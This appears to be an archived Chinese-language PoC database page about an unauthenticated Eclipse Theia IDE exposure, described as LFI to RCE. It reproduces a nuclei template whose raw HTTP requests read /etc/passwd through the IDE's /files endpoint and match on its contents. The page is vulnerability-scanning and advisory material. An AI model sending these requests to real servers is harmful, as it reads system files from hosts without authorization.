---
title: 'theia-lfi-to-rce: Eclipse Theia IDE - LFI to RCE'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Eclipse Theia IDE
published: '2026-01-24'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/theia-lfi-to-rce.yaml
biupoc_url: https://poc.biu.life/ti/09hrol8IaYN-45YdvBsEQDoldixvdykEeFy0wjuQXaUj5dpQaGweG2dJp5Q_YW1tiIFxIPphorv_gv8DxVlgQF8-sujZeQ
references:
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
- https://pentest-tools.com/vulnerabilities-exploits/eclipse-theia-ide-lfi-to-rce_28686
- https://github.com/projectdiscovery/nuclei-templates
- https://gitlab.eclipse.org/security/vulnerability-reports/-/issues/332
- https://github.com/eclipse-theia/theia-ide/security
---

# theia-lfi-to-rce: Eclipse Theia IDE - LFI to RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/09hrol8IaYN-45YdvBsEQDoldixvdykEeFy0wjuQXaUj5dpQaGweG2dJp5Q_YW1tiIFxIPphorv_gv8DxVlgQF8-sujZeQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Eclipse Theia IDE
- **收录日期**：2026-01-24
- **PoC 状态**：Public

## 描述

Detected Eclipse Theia IDE was exposed without authentication, allowing unauthenticated attackers to access the web-based IDE with terminal capabilities, file system access, and arbitrary command execution.

## PoC

```yaml
id: theia-lfi-to-rce

info:
  name: Eclipse Theia IDE - LFI to RCE
  author: 0x_Akoko
  severity: critical
  description: |
    Detected Eclipse Theia IDE was exposed without authentication, allowing unauthenticated attackers to access the web-based IDE with terminal capabilities, file system access, and arbitrary command execution.
  reference:
    - https://theia-ide.org/
  metadata:
    verified: true
    max-request: 2
  tags: theia,ide,lfi,file-read,unauth,rce,vuln

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET /files/?uri=file:///etc/passwd HTTP/1.1
        Host: {{Hostname}}

      - |
        GET /files/download/?id={{file_id}} HTTP/1.1
        Host: {{Hostname}}

    extractors:
      - type: json
        name: file_id
        part: body
        internal: true
        json:
          - '.id'

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"

      - type: status
        status:
          - 200
# digest: 4b0a0048304602210085dc26757bbb5415c3cecd94d64a561faca3e8f7b9f42ecd8b902c00c1875ae6022100df9e694a53c71aeb77bd8a56ebf315058e9d42a6f9fbcc6db76a15d8ba10b241:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_theia-lfi-to-rce-eclipse-theia-ide-lfi-to-rce.yaml`](../../pocs/2026/2026_theia-lfi-to-rce-eclipse-theia-ide-lfi-to-rce.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/theia-lfi-to-rce.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
- https://pentest-tools.com/vulnerabilities-exploits/eclipse-theia-ide-lfi-to-rce_28686
- https://github.com/projectdiscovery/nuclei-templates
- https://gitlab.eclipse.org/security/vulnerability-reports/-/issues/332
- https://github.com/eclipse-theia/theia-ide/security
